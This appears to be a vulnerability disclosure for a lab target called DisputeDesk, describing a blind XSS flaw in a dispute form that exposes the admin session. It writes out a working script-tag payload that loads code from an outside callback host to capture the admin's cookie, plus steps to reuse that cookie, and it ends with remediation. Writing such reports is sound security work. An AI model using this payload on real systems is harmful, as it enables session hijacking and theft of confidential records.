## Title
Blind XSS - DisputeDesk

## Description
**Affected URL:** https://disputedesk.pwnedbox.site/

**Affected Parameter / Field:** `Name`, `Phone`, `Company / merchant`, `Transaction reference`, `What happened?`, `Desired resolution`, and `Evidence summary` (Dispute Filing Form)  

**Vulnerability Type:** Blind Cross-Site Scripting (Blind XSS) -> Admin Account Takeover

A **Blind Cross-Site Scripting (XSS)** vulnerability exists across multiple input fields (**Name**, **Phone**, **Company / merchant**, **Transaction reference**, **What happened?**, **Desired resolution**, and **Evidence summary**) of the public dispute submission form (`https://disputedesk[.]pwnedbox.site/file.php`). User-supplied input submitted when filing a dispute is stored in the backend database and rendered unescaped inside the **Latest cases** table on the administrative dashboard (`/admin/index.php`).

Because the `PHPSESSID` session cookie lacks the `HttpOnly` flag and the application fails to sanitize HTML tags or enforce a Content Security Policy, an unauthenticated attacker can inject an external script payload (`<sCRipT src=...>`) that executes automatically as soon as an administrator logs into `/admin/index.php`—exfiltrating the administrator's session cookie and enabling **full administrative account takeover**.

## Steps to Reproduce
1. Navigate to `https://disputedesk.pwnedbox.site/file.php`, fill in valid details for **Email** and **Amount**, enter `'"><sCRipT src="https://xss[.]report/c/{account_name}"></sCRipT>` into **Name** (and other text fields), and submit the dispute.
2. Log in to the admin portal (`https://disputedesk[.]pwnedbox.site/admin/login.php`), which redirects to the admin dashboard (`https://disputedesk[.]pwnedbox.site/admin/index.php`).
3. Observe on `xss[.]report` that the Blind XSS callback fires immediately upon loading `/admin/index.php`—capturing the admin URL, screenshot, and non-`HttpOnly` `PHPSESSID` cookie (`46595f4a1879d4c2afc6fd69946e3258`).
4. In an unauthenticated browser session, replace the `PHPSESSID` cookie value via DevTools (`Application -> Cookies`) with the captured admin `PHPSESSID` and navigate to `https://disputedesk[.]pwnedbox.site/admin/index.php` to confirm full administrative access.

## POC (Proof of Concept)
**1. Submit dispute form with payload in input fields on https://disputedesk.pwnedbox.site/**

<img width="1000" height="506" alt="image" src="https://github.com/user-attachments/assets/9adde848-77e7-476e-97e5-e087f3dd6df6" />


**2. Log in as admin to trigger payload on dashboard**

<img width="1000" height="480" alt="image" src="https://github.com/user-attachments/assets/8c1fb8cd-9bc7-487c-9d84-cb0ab4f7231a" />


**3. See that admin's cookie has been captured via xss.report**

<img width="1000" height="514" alt="image" src="https://github.com/user-attachments/assets/21d350f2-58a5-4404-8123-950bc4c6624a" />


**4. Use cookie of admin in normal user's browser session**

<img width="1000" height="465" alt="image" src="https://github.com/user-attachments/assets/3b93f604-aea9-49bc-ada1-b21d9a8d60bd" />


**5. Observe admin account takeover**

<img width="1000" height="469" alt="image" src="https://github.com/user-attachments/assets/853a7f65-ddb2-41fa-920e-30be4f41e25d" />


## Impact
An unauthenticated external attacker can achieve **full administrative account takeover** simply by filing a public dispute—without even requiring the administrator to open the individual case details, since the payload executes directly on the main `/admin/index.php` dashboard. Successful exploitation allows an attacker to:
* Steal active administrator session cookies (`PHPSESSID`) and hijack privileged Case Operations admin sessions.
* View, modify, approve, resolve, or delete all confidential financial disputes and claimant records.
* Deface the platform or pivot to further server-side attacks from the authenticated admin panel.

## Remediation
* **Context-Aware Output Encoding:** Encode all user-supplied dispute fields (`Name`, `Phone`, `Company / merchant`, `Transaction reference`, `What happened?`, `Desired resolution`, `Evidence summary`, etc.) using HTML entity encoding (`<` to `&lt;`, `>` to `&gt;`, `"` to `&quot;`, `'` to `&#x27;`) before rendering them inside `/admin/index.php` and `/admin/cases.php`.
* **Set `HttpOnly` and `Secure` Cookie Flags:** Configure the `PHPSESSID` session cookie with `HttpOnly`, `Secure`, and `SameSite=Strict` (or `Lax`) attributes so sensitive session tokens cannot be read via `document.cookie`.
* **Implement Content Security Policy (CSP):** Configure a strict `Content-Security-Policy` HTTP response header (e.g., `default-src 'self'; script-src 'self'`) to block unauthorized external script domains and inline JavaScript execution.
